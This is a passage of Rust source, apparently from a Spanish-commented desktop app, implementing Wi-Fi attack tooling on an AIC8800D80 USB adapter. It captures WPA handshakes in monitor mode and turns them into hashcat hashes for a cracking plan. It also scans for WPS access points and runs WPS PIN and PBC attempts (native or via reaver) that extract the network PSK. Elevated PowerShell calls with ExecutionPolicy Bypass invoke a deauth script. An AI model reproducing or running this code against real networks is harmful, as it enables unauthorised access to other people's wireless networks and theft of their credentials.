        if std::path::Path::new(&cracked_path).exists() { let _ = std::fs::remove_file(&cracked_path); }
        return AicHandshakeResult { success: false,
            message: format!("❌ pcap sin hash crackeable. {partial}{diag}{}{alt_msg}{keep}", conv.messages.join("; ")),
            pcap: pcap.to_string(), hash22000: hash22000.to_string(), cracked: String::new(),
            output: log_text, crack_delegated: false, hash_count: 0 };
    }

    // E0-33: aquí NO se lanza hashcat. El crack lo ejecuta el plan dirigido
    // (`crack_plan_run_bg`) desde la UI: keygens, wordlists, reglas, máscaras y
    // registro persistente de etapas agotadas. Antes se gastaba una pasada de
    // `rockyou` suelto y el .22000 nunca entraba en el plan.
    // `cracked_path` se definió antes del bloque `total==0`.
    // F11 cont.88: no perder una línea matching por delante de entradas viejas.
    // El `.cracked` puede ser de OTRO material en la misma ruta compartida;
    // solo cuenta una línea cuyo hash esté en el `.22000` actual.
    let ya_crackeado = find_matching_cracked_line(hash22000, &cracked_path);
    if ya_crackeado.is_none() && std::path::Path::new(&cracked_path).exists() {
        let _ = std::fs::remove_file(&cracked_path); // obsoleto, no hay matching actual
    }
    let (success, message) = match &ya_crackeado {
        Some(pw) => (true, format!("✅ Handshake ya crackeado antes: {} (hash={hash22000})", pw)),
        None => (true, format!(
            "✅ EAPOL capturado y .22000 generado ({total} hash(es)). Crack delegado al plan dirigido \
             (keygens → wordlists/reglas → máscaras); no se lanza hashcat suelto. pcap={pcap}")),
    };
    AicHandshakeResult {
        success,
        message,
        pcap: pcap.to_string(),
        hash22000: hash22000.to_string(),
        cracked: ya_crackeado.unwrap_or_default(),
        output: log_text,
        crack_delegated: true,
        hash_count: total,
    }
}

// ── Monitor RX AIC8800D80 por USB crudo (WinUSB) -> .pcap -> .22000 ──────────
// Medido 2026-12-06: `aic_fw monmulti` entrega tramas reales (CH1 1022, CH6
// 874, CH36 995) y ahora escribe .pcap (DLT 105). La vía Npcap de monitor NO
// funciona en AIC (monitor_capable=false); esta sí. Rebind reversible con
// restauración del vendor en `finally` (aic_deauth.ps1 -Mode monitor).
#[derive(Serialize)]
pub struct AicMonResult {
    pub success: bool,
    pub message: String,
    pub pcap: String,
    pub hash22000: String,
    pub hash_count: usize,
    /// false = el script no consiguió devolver el AIC al driver vendor.
    pub restored_vendor: bool,
}

#[command]
pub async fn aic_mon_capture(
    freqs: String,
    seconds: Option<u64>,
    ssid: Option<String>,
) -> AicMonResult {
    let fail = |m: String| AicMonResult {
        success: false, message: m, pcap: String::new(), hash22000: String::new(), hash_count: 0,
        restored_vendor: false,
    };
    // Sin hardcode: la lista de frecuencias la pasa el usuario/UI (MHz).
    let mut list: Vec<u16> = Vec::new();
    for v in freqs.split(',') {
        let v = v.trim();
        if v.is_empty() { continue; }
        match v.parse::<u16>() {
            Ok(f) if (2400..=6000).contains(&f) => list.push(f),
            _ => return fail(format!("❌ frecuencia inválida: '{v}' (MHz entre 2400 y 6000)")),
        }
    }
    if list.is_empty() { return fail("❌ indica al menos una frecuencia (MHz), p.ej. 2412,2437,5180".into()); }
    let secs = seconds.unwrap_or(10).clamp(1, 120);
    let freq_arg = list.iter().map(|f| f.to_string()).collect::<Vec<_>>().join(",");
    let ssid = ssid.unwrap_or_default().trim().to_string();

    let root = match usb_tx_root() { Some(d) => d, None => return fail("❌ Binarios usb_tx no encontrados.".into()) };
    let exe = match usb_tx_exe("aic_fw.exe") { Ok(e) => e, Err(e) => return fail(e) };
    let script = [root.join("aic_deauth.ps1"), root.join("..").join("driver_re").join("usb_tx").join("aic_deauth.ps1")]
        .into_iter().find(|p| p.exists())
        .or_else(|| std::env::var("CARGO_MANIFEST_DIR").ok().and_then(|m|
            std::path::Path::new(&m).parent().map(|w| w.join("driver_re").join("usb_tx").join("aic_deauth.ps1")))
            .filter(|p| p.exists()))
        .map(|p| p.to_string_lossy().into_owned())
        .unwrap_or_else(|| root.join("aic_deauth.ps1").to_string_lossy().into_owned());
    if !std::path::Path::new(&script).exists() { return fail("❌ aic_deauth.ps1 no encontrado.".into()); }
    let usb_inf = [root.join("aic_winusb_pkg").join("aic8800_winusb.inf"), root.join("aic8800_winusb.inf")]
        .iter().find(|p| p.exists()).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();

    let dir = std::env::temp_dir().join("uifipill");
    let _ = std::fs::create_dir_all(&dir);
    let pcap = dir.join("aic_mon.pcap").to_string_lossy().into_owned();
    let hash22000 = format!("{pcap}.22000");
    let public = std::env::var("PUBLIC").unwrap_or_else(|_| std::env::temp_dir().to_string_lossy().into_owned());
    let log = format!("{public}\\aic_mon.log");
    let result_file = format!("{public}\\aic_mon.result");
    let (pcap_m, hash_m) = (pcap.clone(), hash22000.clone());

    let _guard = aic_lock().lock().await;
    let _ = std::fs::remove_file(&pcap);
    let _ = std::fs::remove_file(&hash22000);
    let _ = std::fs::remove_file(&result_file);
    let _ = std::fs::remove_file(format!("{result_file}.out"));
    let _ = std::fs::remove_file(format!("{result_file}.code"));

    // Un solo UAC; el script rebindea a WinUSB y SIEMPRE restaura el vendor.
    let q = |s: &str| s.replace('\'', "''");
    let inner = format!(
        "& '{}' -Mode monitor -Bssid 'none' -Freq {} -Freqs '{}' -TailSecs {} -Pcap '{}' \
         -Exe '{}' -UsbInf '{}' -LogPath '{}' -ResultPath '{}'",
        q(&script), list[0], q(&freq_arg), secs, q(&pcap), q(&exe), q(&usb_inf), q(&log), q(&result_file),
    );
    let spawn = tauri::async_runtime::spawn_blocking(move || {
        crate::process_util::hidden_command("powershell.exe")
            .args(["-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", &inner]).output()
    }).await;
    let _ = match spawn {
        Ok(Ok(o)) => o,
        Ok(Err(e)) => return fail(format!("❌ No se pudo lanzar elevación (UAC): {e}")),
        Err(_) => return fail("❌ join error".into()),
    };
    let log_text = std::fs::read_to_string(&log).unwrap_or_default();
    // `result=2` lo escribe el script SOLO si no consiguió devolver el AIC al
    // driver vendor: la captura puede ser buena, pero la antena se queda en
    // WinUSB. Eso NO puede reportarse como éxito (B1 de la revisión 2026-12-07).
    let result_code = read_result_text(&result_file)
        .and_then(|s| s.strip_prefix("result=").map(|v| v.trim().to_string()))
        .and_then(|v| v.parse::<i32>().ok())
        .or_else(|| result_code_from_log(&log_text));
    let mut restored_vendor = result_code == Some(0)
        || (result_code != Some(2) && log_text.contains("Vendor restored:"));
    // 1.0.109: result=2 → UN reintento de restore antes de devolver (la
    // antena atrapada en WinUSB mataba la sesión entera de la UI, 12:07).
    let mut recovered = false;
    if !restored_vendor && result_code == Some(2) && retry_vendor_restore_once().await {
        restored_vendor = true;
        recovered = true;
    }
    let pcap_len = std::fs::metadata(&pcap).map(|m| m.len()).unwrap_or(0);
    if pcap_len <= 24 {
        let res = read_result_text(&result_file).unwrap_or_default();
        let code = read_result_text(&format!("{result_file}.code")).unwrap_or_default();
        // 1.0.110: `restored_vendor` honesto también aquí (antes el fail
        // hardcodeaba false aunque el reintento hubiera restaurado).
        let mut m = format!(
            "❌ pcap vacío ({pcap_len} B) (result='{}' code='{}'). Log: {log}\n{log_text}",
            res.trim(), code.trim());
        if recovered { m = format!("{m} (vendor restaurado en el reintento automático)"); }
        return AicMonResult {
            success: false, message: m, pcap, hash22000, hash_count: 0, restored_vendor,
        };
    }
    let conv = crate::pcap_convert::convert_pcap_to_22000_with_ssid(
        pcap_m.clone(), hash_m.clone(), if ssid.is_empty() { None } else { Some(ssid.as_str()) }).await;
    let hash_count = count_wpa_lines(&std::fs::read_to_string(&hash22000).unwrap_or_default());
    let success = restored_vendor && (result_code == Some(0) || recovered);
    let mut message = if hash_count > 0 {
        format!("✅ Monitor AIC capturado y convertido: {hash_count} hash(es) en {hash22000}. Crack con el plan dirigido.")
    } else {
        format!("✅ Monitor AIC capturó tramas reales en un pcap, pero no había EAPOL/PMKID utilizable (0 hashes). {} \
                 Prueba con más segundos o un canal con clientes activos.", conv.messages.join("; "))
    };
    if !restored_vendor {
        if result_code == Some(2) {
            message = format!("⚠️ Captura OK pero el driver vendor NO se restauró (result=2, CRITICAL): la antena sigue en WinUSB. Usa «Restaurar antena». {message}");
        } else {
            message = format!("⚠️ Captura OK pero sin confirmación de restauración del vendor (result={result_code:?}). Verifica con usb_raw_restore. {message}");
        }
    } else if recovered {
        message = format!("⚠️ Captura OK; el vendor no se restauró a la primera (result=2) pero sí en el reintento automático. {message}");
    } else if result_code != Some(0) {
        message = format!("⚠️ Captura con avisos (result={result_code:?}). {message}");
    }
    AicMonResult {
        success,
        message,
        pcap,
        hash22000,
        hash_count,
        restored_vendor,
    }
}

// ── WPS por RX real AIC8800D80 (sin Npcap monitor) ──────────────────────────

/// E0-43: aplica UN atributo WPS (id + valor) a una entrada. Compartido por la
/// ruta monitor (DLT127) y la AIC (DLT105) para que ambas expongan lo mismo.
/// Solo escribe lo que el IE trae: si un AP no anuncia un atributo, el campo
/// queda en None/false en vez de inventar un valor.
fn apply_wps_attr(id: u16, val: &[u8], out: &mut crate::commands::WashEntry) {
    match id {
        0x104a if !val.is_empty() => {
            let v = val[0];
            out.wps_version = match v {
                0x10 => "1.0".into(),
                0x20 => "2.0".into(),
                _ => format!("{}.{}", v >> 4, v & 0x0f),
            };
        }
        0x1008 if val.len() >= 2 => {
            out.wps_config_methods = Some(u16::from_be_bytes([val[0], val[1]]));
        }
        0x1012 if val.len() >= 2 => {
            out.wps_password_id = Some(u16::from_be_bytes([val[0], val[1]]));
        }
        0x1041 if !val.is_empty() => out.wps_selected_registrar = val[0] != 0,
        0x1044 if !val.is_empty() => out.wps_state = Some(val[0]),
        0x1057 if !val.is_empty() => out.wps_locked = val[0] != 0,
        _ => {}
    }
}

/// E0-43: recorre la lista de atributos WPS (id u16 + len u16 BE + valor).
fn apply_wps_attrs(mut x: &[u8], out: &mut crate::commands::WashEntry) {
    while x.len() >= 4 {
        let id = u16::from_be_bytes([x[0], x[1]]);
        let n = u16::from_be_bytes([x[2], x[3]]) as usize;
        if x.len() < 4 + n { break; }
        apply_wps_attr(id, &x[4..4 + n], out);
        x = &x[4 + n..];
    }
}

/// Entrada WPS de UN beacon/probe-response 802.11 (sin radiotap), o None
/// si no lleva IE WPS. Espejo de la lógica de
/// `parse_wps_from_raw_dlt105_pcap` para reusarla vía walk_pcap en la
/// ruta monitor DLT127 (1.0.114). Acepta subtipo WPS 1 y 4.
#[cfg(test)]
pub(crate) fn wps_entry_from_beacon(frame: &[u8]) -> Option<crate::commands::WashEntry> {
    if frame.len() < 36 { return None; }
    let fc0 = frame[0];
    let sub = (fc0 >> 4) & 15;
    if (fc0 >> 2) & 3 != 0 || (sub != 8 && sub != 5) { return None; }
    let bssid = frame[16..22].iter().map(|b| format!("{b:02X}")).collect::<Vec<_>>().join(":");
    let mut entry = crate::commands::WashEntry {
        bssid, channel: None, rssi: None,
        wps_version: String::new(), wps_locked: false,
        wps_config_methods: None, wps_password_id: None,
        wps_state: None, wps_selected_registrar: false,
        essid: String::new(),
    };
    let mut found_wps = false;
    let mut tags = &frame[36..];
    while tags.len() >= 2 {
        let id = tags[0];
        let n = tags[1] as usize;
        if tags.len() < 2 + n { break; }
        let val = &tags[2..2 + n];
        match id {
            0 if entry.essid.is_empty() => entry.essid = String::from_utf8_lossy(val).to_string(),
            3 if !val.is_empty() => entry.channel = Some(val[0]),
            221 if val.len() >= 4
                && val[0] == 0x00 && val[1] == 0x50 && val[2] == 0xf2 && (val[3] == 4 || val[3] == 1) => {
                found_wps = true;
                apply_wps_attrs(&val[4..], &mut entry);
            }
            _ => {}
        }
        tags = &tags[2 + n..];
    }
    if found_wps { Some(entry) } else { None }
}

pub fn parse_wps_from_raw_dlt105_pcap(bytes: &[u8]) -> Vec<crate::commands::WashEntry> {
    fn read_u32le(x: &[u8], off: usize) -> Option<u32> {
        Some(u32::from_le_bytes(x.get(off..off + 4)?.try_into().ok()?))
    }
    fn mac_str(m: &[u8]) -> String {
        m.iter().map(|b| format!("{b:02X}")).collect::<Vec<_>>().join(":")
    }
    fn new_entry(bssid: String) -> crate::commands::WashEntry {
        crate::commands::WashEntry {
            bssid, channel: None, rssi: None,
            wps_version: String::new(), wps_locked: false,
            wps_config_methods: None, wps_password_id: None,
            wps_state: None, wps_selected_registrar: false,
            essid: String::new(),
        }
    }

    if bytes.len() < 24 { return vec![]; }
    // AIC raw `aic_mon`: pcap little-endian + DLT_IEEE802_11 (105).
    if read_u32le(bytes, 0) != Some(0xa1b2_c3d4) { return vec![]; }
    if read_u32le(bytes, 20).unwrap_or(0) != 105 { return vec![]; }

    let mut out: Vec<crate::commands::WashEntry> = vec![];
    let mut off = 24usize;
    while off + 16 <= bytes.len() {
        let incl = read_u32le(bytes, off + 8).unwrap_or(0) as usize;
        off += 16;
        if incl == 0 || incl > bytes.len().saturating_sub(off) { break; }
        let frame = &bytes[off..off + incl];
        off += incl;
        if frame.len() < 36 { continue; }
        let fc0 = frame[0];
        if (fc0 >> 2) & 3 != 0 || (fc0 >> 4) & 15 != 8 { continue; } // beacon
        let bssid = mac_str(&frame[16..22]);
        let mut essid = String::new();
        let mut channel = None;
        let mut found_wps = false;
        let mut wps = new_entry(bssid.clone());
        let mut tags = &frame[36..];
        while tags.len() >= 2 {
            let id = tags[0];
            let n = tags[1] as usize;
            if tags.len() < 2 + n { break; }
            let val = &tags[2..2 + n];
            match id {
                0 if essid.is_empty() => essid = String::from_utf8_lossy(val).to_string(),
                3 if !val.is_empty() => channel = Some(val[0]),
                221 if val.len() >= 4
                    && val[0] == 0x00 && val[1] == 0x50 && val[2] == 0xf2 && val[3] == 4 => {
                    apply_wps_attrs(&val[4..], &mut wps);
                    found_wps = true;
                }
                _ => {}
            }
            tags = &tags[2 + n..];
        }
        if !found_wps { continue; }
        if let Some(idx) = out.iter().position(|e| e.bssid == bssid) {
            if out[idx].essid.is_empty() { out[idx].essid = essid; }
            if out[idx].channel.is_none() { out[idx].channel = channel; }
            if out[idx].wps_version.is_empty() { out[idx].wps_version = wps.wps_version; }
            if out[idx].wps_config_methods.is_none() { out[idx].wps_config_methods = wps.wps_config_methods; }
            if out[idx].wps_password_id.is_none() { out[idx].wps_password_id = wps.wps_password_id; }
            if out[idx].wps_state.is_none() { out[idx].wps_state = wps.wps_state; }
            out[idx].wps_selected_registrar |= wps.wps_selected_registrar;
            out[idx].wps_locked |= wps.wps_locked;
        } else {
            let mut e = new_entry(bssid);
            e.essid = essid;
            e.channel = channel;
            e.wps_version = wps.wps_version;
            e.wps_locked = wps.wps_locked;
            e.wps_config_methods = wps.wps_config_methods;
            e.wps_password_id = wps.wps_password_id;
            e.wps_state = wps.wps_state;
            e.wps_selected_registrar = wps.wps_selected_registrar;
            out.push(e);
        }
    }
    out
}

/// BSSIDs vistos en beacons/probe-responses de un pcap DLT105 (a2/TA).
/// Complementa a `parse_wps_from_raw_dlt105_pcap`: permite distinguir
/// «sin WPS medido» (visto sin IE WPS) de «no medido» (no visto).
#[cfg(test)]
pub fn seen_bssids_from_raw_dlt105_pcap(bytes: &[u8]) -> Vec<String> {
    fn read_u32le(x: &[u8], off: usize) -> Option<u32> {
        Some(u32::from_le_bytes(x.get(off..off + 4)?.try_into().ok()?))
    }
    if bytes.len() < 24 { return vec![]; }
    if read_u32le(bytes, 0) != Some(0xa1b2_c3d4) { return vec![]; }
    if read_u32le(bytes, 20).unwrap_or(0) != 105 { return vec![]; }
    let mut out: Vec<String> = Vec::new();
    let mut off = 24usize;
    while off + 16 <= bytes.len() {
        let incl = read_u32le(bytes, off + 8).unwrap_or(0) as usize;
        off += 16;
        if incl == 0 || incl > bytes.len().saturating_sub(off) { break; }
        let frame = &bytes[off..off + incl];
        off += incl;
        if frame.len() < 24 { continue; }
        let fc = u16::from_le_bytes([frame[0], frame[1]]);
        if (fc >> 2) & 3 != 0 { continue; }
        let sub = (fc >> 4) & 15;
        if sub != 8 && sub != 5 { continue; }
        let mac: String = frame[10..16].iter().map(|b| format!("{b:02X}")).collect::<Vec<_>>().join(":");
        if !out.contains(&mac) { out.push(mac); }
    }
    out
}

#[command]
pub async fn aic_wps_scan(
    freqs: String,
    seconds: Option<u64>,
) -> Result<Vec<crate::commands::WashEntry>, String> {
    if freqs.trim().is_empty() { return Err("indica frecuencias MHz reales para WPS".into()); }
    let secs = seconds.unwrap_or_else(|| crate::app_config::num("clientsScan.secondsPerFreq", 6));
    let mon = aic_mon_capture(freqs, Some(secs), None).await;
    if mon.pcap.is_empty() { return Err(mon.message); }
    let bytes = std::fs::read(&mon.pcap).map_err(|e| format!("leer pcap AIC WPS: {e}"))?;
    Ok(parse_wps_from_raw_dlt105_pcap(&bytes))
}

/// 1.0.148: canal 802.11 desde MHz (2,4/5 GHz).
fn freq_to_channel(freq: u16) -> u8 {
    match freq {
        2412..=2472 => ((freq - 2407) / 5) as u8,
        5170..=5825 => ((freq - 5000) / 5) as u8,
        _ => 0,
    }
}

/// El servicio del AIC en Windows debe ser vendor/WinUSB para el probe nativo;
/// USBIP/VBoxUSB/otro se enruta al Motor Linux (WSL) sin desconectar.
fn service_is_windows_native(service: &str) -> bool {
    let s = service.to_lowercase();
    s.contains("aicusbwifi") || s.contains("winusb")
}

fn aic_windows_binding_state() -> &'static str {
    let ps = r"$d=Get-PnpDevice -PresentOnly -ErrorAction SilentlyContinue | Where-Object { $_.InstanceId -like 'USB\VID_A69C*PID_8D83*' }; if ($d) { $d | ForEach-Object { (Get-PnpDeviceProperty -InstanceId $_.InstanceId -KeyName DEVPKEY_Device_Service -ErrorAction SilentlyContinue).Data } }";
    let out = crate::process_util::hidden_command("powershell")
        .args(["-NoProfile", "-Command", ps])
        .output();
    let Ok(o) = out else { return "unknown" };
    let text = String::from_utf8_lossy(&o.stdout);
    let mut native = false;
    let mut other = false;
    for line in text.lines() {
        let s = line.trim();
        if s.is_empty() { continue; }
        if service_is_windows_native(s) { native = true; } else { other = true; }
    }
    if native { "native" } else if other { "usbip" } else { "unknown" }
}

/// Estado para la UI: "native" (probe Windows), "usbip" (Motor Linux) o
/// "unknown" (no detectado; el caller debe ser conservador y usar nativo).
#[command]
pub fn wps_aic_binding_state() -> String {
    aic_windows_binding_state().to_string()
}

/// 1.0.148: traduce el resultado de reaver Linux al contrato de la sonda
/// nativa. Éxito solo con PSK real; el PIN sin M8 no se marca como PSK.
fn linux_reaver_to_probe(r: crate::linux_engine::LinuxReaverResult, ssid: String, antenna: &str) -> AicWpsProbeResult {
    let credential = r.psk.as_ref().map(|psk| AicWpsCredential {
        ssid: ssid.clone(),
        psk: psk.clone(),
        psk_hex: psk.bytes().map(|b| format!("{b:02x}")).collect(),
        auth_type: 0,
        encr_type: 0,
    });
    AicWpsProbeResult {
        success: r.psk.is_some(),
        pin_first_half_ok: false,
        associated: r.pin.is_some() || r.psk.is_some(),
        m2: false, m3: false, m4: false, m5: false, m6: false, m7: false, m8: false,
        eap_success: false,
        setup_locked: false,
        cfg_error: None,
        credential,
        restored_vendor: false,
        message: format!("Motor Linux ({antenna}): {}", r.message),
        output: r.output,
    }
}

/// 1.0.148: si el AIC está en VBoxUSB/USBIP, el script nativo Windows lo
/// rechaza. Explica el enrutado sin exigir desconectar: el AIC compartido por
/// USB/IP se usa desde el Motor Linux (WSL); RT73 2,4 para 2,4 GHz.
fn wps_binding_hint(log_text: &str) -> Option<String> {
    if log_text.contains("VBoxUSB") || log_text.contains("Binding vendor inesperado") {
        Some("⚠️ El AIC está en VBoxUSB/USBIP (no vendor/WinUSB), así que el probe nativo Windows no puede tomarlo. No lo desconectes: está compartido por USB/IP y el Motor Linux (WSL) lo usa (wlan0/wlan1). Para 2,4 GHz usa RT73 (wlan1) o el motor Linux; el reintento M2D nativo aplica solo con el AIC en vendor/WinUSB. Revisa el log para el binding exacto.".to_string())
    } else {
        None
    }
}

// ── E0-44: sonda WPS nativa (1 intento de PIN) por AIC WinUSB ────────────────

#[derive(Debug, Default, PartialEq)]
pub(crate) struct WpsProbeSummary {
    pub associated: bool,
    /// Código de estado del AssocResp (`assoc=Some(N)`); None si no se asoció.
    pub assoc_status: Option<u16>,
    pub identity: bool,
    pub m1: bool,
    pub m2: bool,
    pub m3: bool,
    pub m4: bool,
    pub m5: bool,
    pub m6: bool,
    pub m7: bool,
    pub m8: bool,
    pub cred: bool,
    pub cfg_error: Option<u16>,
    pub eap_fail: bool,
    pub eap_success: bool,
    pub arg_error: bool,
    pub attempts: u64,
    /// `single`, `credential`, `exhausted`, `max_attempts`, `locked`,
    /// `cancelled`, `unassociated`, `pin_confirmed`, `aborted`... (token `loop=`).
    pub loop_kind: String,
    /// PIN confirmado (M4+M6) reportado por el worker, si lo hubo.
    pub pin_ok: Option<String>,
    /// Reintentos M2D de la sonda manual (0 en bucle/Auto).
    pub m2d_retries: u32,
}

/// Motivo real de una asociación 802.11 no completada (sin mensajes obsoletos
/// de bloqueos ya superados). `None` = el AP no devolvió AssocResp.
fn assoc_failure_text(status: Option<u16>) -> String {
    match status {
        Some(17) => "el AP rechazó la asociación (AssocResp status 17: AP unable to handle additional associated stations)".to_string(),
        Some(c) => format!("el AP rechazó la asociación (AssocResp status {c})"),
        None => "el AP no devolvió AssocResp".to_string(),
    }
}

/// Interpreta la línea `AIC_WPS_PROBE_RESULT` del worker. Devuelve None si no
/// llegó (el script no produjo salida o UAC cancelado). No inventa: cada
/// booleano sale del token real de esa línea.
pub(crate) fn parse_wps_probe_result(out: &str) -> Option<WpsProbeSummary> {
    let line = out.lines().find(|l| l.contains("AIC_WPS_PROBE_RESULT"))?;
    let toks: Vec<&str> = line.split_whitespace().collect();
    let get = |k: &str| toks.iter().find_map(|t| t.strip_prefix(k));
    let flag = |k: &str| get(k).map(|v| v == "true").unwrap_or(false);
    let assoc_status = get("assoc=")
        .and_then(|v| v.strip_prefix("Some("))
        .and_then(|v| v.strip_suffix(')'))
        .and_then(|v| v.parse::<u16>().ok());
    Some(WpsProbeSummary {
        associated: assoc_status == Some(0),
        assoc_status,
        identity: flag("identity="),
        m1: flag("m1="),
        m2: flag("m2="),
        m3: flag("m3="),
        m4: flag("m4="),
        m5: flag("m5="),
        m6: flag("m6="),
        m7: flag("m7="),
        m8: flag("m8="),
        cred: flag("cred="),
        cfg_error: get("cfg_error=")
            .and_then(|v| v.strip_prefix("Some("))
            .and_then(|v| v.strip_suffix(')'))
            .and_then(|v| v.parse::<u16>().ok()),
        eap_fail: flag("eap_fail="),
        eap_success: flag("eap_success="),
        arg_error: get("error=").is_some(),
        attempts: get("attempts=").and_then(|v| v.parse().ok()).unwrap_or(0),
        loop_kind: get("loop=").unwrap_or("").to_string(),
        pin_ok: get("pin_ok=").and_then(|v| if v == "none" { None } else { Some(v.to_string()) }),
        m2d_retries: get("m2d_retries=").and_then(|v| v.parse().ok()).unwrap_or(0),
    })
}

/// Resumen de la línea `AIC_WPS_REG_RESULT` del modo registrador (F6).
#[derive(Default)]
pub(crate) struct WpsRegSummary {
    assoc: Option<u16>,
    m1: bool,
    m2: bool,
    m3: bool,
    m4: bool,
    m5: bool,
    m6: bool,
    m7: bool,
    pixie_pin: String,
    pixie_none: String,
    inconclusive: Option<String>,
    cancelled: bool,
    arg_error: bool,
}

/// Interpreta la línea `AIC_WPS_REG_RESULT`; no inventa: cada booleano sale
/// del token real. El `inconclusive` puede llevar espacios, así que se parte
/// por `inconclusive=` y se corta en ` cancelled=`.
pub(crate) fn parse_wps_reg_result(out: &str) -> Option<WpsRegSummary> {
    let line = out.lines().find(|l| l.contains("AIC_WPS_REG_RESULT"))?;
    let (head, tail) = line.split_once("inconclusive=").unwrap_or((line, ""));
    let toks: Vec<&str> = head.split_whitespace().collect();
    let get = |k: &str| toks.iter().find_map(|t| t.strip_prefix(k));
    let flag = |k: &str| get(k).map(|v| v == "true").unwrap_or(false);
    let inconclusive = if tail.is_empty() {
        None
    } else {
        let rest = tail.split(" cancelled=").next().unwrap_or(tail).trim();
        let r = rest
            .strip_prefix("Some(\"")
            .and_then(|v| v.strip_suffix(')'))
            .or_else(|| rest.strip_prefix("Some(").and_then(|v| v.strip_suffix(')')))
            .unwrap_or(rest)
            .trim()
            .trim_matches('"');
        if r.is_empty() || r == "None" {
            None
        } else {
            Some(r.to_string())
        }
    };
    Some(WpsRegSummary {
        assoc: get("assoc=")
            .and_then(|v| v.strip_prefix("Some(")?.strip_suffix(')')?.parse::<u16>().ok()),
        m1: flag("m1="),
        m2: flag("m2="),
        m3: flag("m3="),
        m4: flag("m4="),
        m5: flag("m5="),
        m6: flag("m6="),
        m7: flag("m7="),
        pixie_pin: get("pixie_pin=").unwrap_or("none").to_string(),
        pixie_none: get("pixie_none=").unwrap_or("").to_string(),
        inconclusive,
        cancelled: flag("cancelled="),
        arg_error: get("error=").is_some(),
    })
}

/// Credencial real parseada de `AIC_WPS_CRED` (solo si M8 la entregó).
#[derive(Serialize, Clone, Debug, PartialEq, Eq)]
pub struct AicWpsCredential {
    pub ssid: String,
    /// PSK como texto si es UTF-8 válido; si no, representación hex.
    pub psk: String,
    pub psk_hex: String,
    pub auth_type: u16,
    pub encr_type: u16,
}

fn decode_hex(s: &str) -> Option<Vec<u8>> {
    if s.len() % 2 != 0 {
        return None;
    }
    (0..s.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(s.get(i..i + 2)?, 16).ok())
        .collect()
}

/// Interpreta la línea `AIC_WPS_CRED` (hex, sin ambigüedad de comillas).
fn parse_wps_credential(out: &str) -> Option<AicWpsCredential> {
    let line = out.lines().find(|l| l.contains("AIC_WPS_CRED "))?;
    let toks: Vec<&str> = line.split_whitespace().collect();
    let get = |k: &str| toks.iter().find_map(|t| t.strip_prefix(k));
    let ssid_hex = get("ssid_hex=")?;
    let psk_hex = get("psk_hex=")?;
    let psk_bytes = decode_hex(psk_hex)?;
    if psk_bytes.is_empty() {
        return None;
    }
    let ssid_bytes = decode_hex(ssid_hex)?;
    let psk = match String::from_utf8(psk_bytes) {
        Ok(s) => s,
        Err(_) => format!("hex:{psk_hex}"),
    };
    Some(AicWpsCredential {
        ssid: String::from_utf8_lossy(&ssid_bytes).into_owned(),
        psk,
        psk_hex: psk_hex.to_string(),
        auth_type: get("auth=").and_then(|v| v.parse().ok()).unwrap_or(0),
        encr_type: get("encr=").and_then(|v| v.parse().ok()).unwrap_or(0),
    })
}

#[derive(Serialize)]
pub struct AicWpsProbeResult {
    /// Solo `true` con PSK real parseada de M8 (regla E0-46: la mitad 1ª no es éxito).
    pub success: bool,
    /// M4 sin ConfigError = la PRIMERA mitad del PIN fue aceptada.
    pub pin_first_half_ok: bool,
    pub associated: bool,
    pub m2: bool,
    pub m3: bool,
    pub m4: bool,
    pub m5: bool,
    pub m6: bool,
    pub m7: bool,
    pub m8: bool,
    pub eap_success: bool,
    pub setup_locked: bool,
    pub cfg_error: Option<u16>,
    pub credential: Option<AicWpsCredential>,
    pub restored_vendor: bool,
    pub message: String,
    pub output: String,
}

/// E0-44/E0-46: UN intento de PIN WPS con el AIC8800D80 (enrollee nativo,
/// sin Npcap). La UI exige confirmación explícita antes de llamar. Recorre M1-M8 en el worker; éxito SOLO con la
/// PSK real parseada de la credencial de M8. Si la asociación 802.11 no
/// completa se reporta tal cual (bloqueo medido del AIC en Windows).
#[command]
pub async fn aic_wps_probe(
    bssid: String,
    freq: u16,
    ssid: String,
    pin: String,
) -> AicWpsProbeResult {
    let fail = |msg: String| AicWpsProbeResult {
        success: false, pin_first_half_ok: false, associated: false,
        m2: false, m3: false, m4: false, m5: false, m6: false,
        m7: false, m8: false, eap_success: false, setup_locked: false,
        cfg_error: None, credential: None,
        restored_vendor: false, message: msg, output: String::new(),
    };
    let bssid = bssid.trim().to_lowercase();
    if !is_mac(&bssid) { return fail("❌ BSSID inválido".into()); }
    if !(2412..=5865).contains(&freq) { return fail("❌ Frecuencia fuera de 2,4/5 GHz (2412–5865 MHz)".into()); }
    let ssid = ssid.trim().to_string();
    if ssid.is_empty() || ssid.len() > 32 { return fail("❌ SSID vacío o > 32 bytes".into()); }
    let pin_trim = pin.trim().to_string();
    let is_pbc = pin_trim.eq_ignore_ascii_case("pbc");
    let pin_digits: String = if is_pbc {
        "pbc".to_string()
    } else {
        let d: String = pin_trim.chars().filter(|c| c.is_ascii_digit()).collect();
        if d.len() != 7 && d.len() != 8 {
            return fail("PIN debe tener 7 u 8 digitos (con 7 se calcula el checksum), o 'pbc' para Push Button".into());
        }
        d
    };

    // 1.0.148: si el AIC no es vendor/WinUSB (USBIP/VBoxUSB), el probe nativo
    // Windows no puede tomarlo. Enruta a reaver Linux (RT73 2,4 / AIC 5 GHz)
    // sin desconectar el dispositivo compartido por USB/IP.
    if aic_windows_binding_state() == "usbip" {
        if is_pbc {
            return fail("⚠️ El AIC no es vendor/WinUSB (USBIP/VBoxUSB), así que el probe nativo PBC no puede tomarlo. El reaver Linux no hace PBC; usa el botón PBC del AP con el motor Linux/wash o deja el AIC en vendor/WinUSB para el probe nativo. No lo desconectes si está compartido por USB/IP.".into());
        }
        let antenna = if freq < 3000 { "148f:2573" } else { "a69c:8d83" };
        let channel = freq_to_channel(freq);
        let secs = crate::app_config::num("linux.reaverSeconds", 300).clamp(20, 3600);
        let r = crate::linux_engine::linux_reaver_antenna(
            bssid.clone(),
            channel,
            antenna.to_string(),
            Some(pin_digits.clone()),
            false,
            secs,
        )
        .await;
        return linux_reaver_to_probe(r, ssid.clone(), antenna);
    }

    let root = match usb_tx_root() {
        Some(d) => d,
        None => return fail("❌ Binarios usb_tx no encontrados (aic_fw.exe). Compila driver_re/usb_tx.".into()),
    };
    let exe = match usb_tx_exe("aic_fw.exe") { Ok(e) => e, Err(e) => return fail(e) };
    let script = [
        root.join("aic_deauth.ps1"),
        root.join("..").join("driver_re").join("usb_tx").join("aic_deauth.ps1"),
    ].into_iter().find(|p| p.exists())
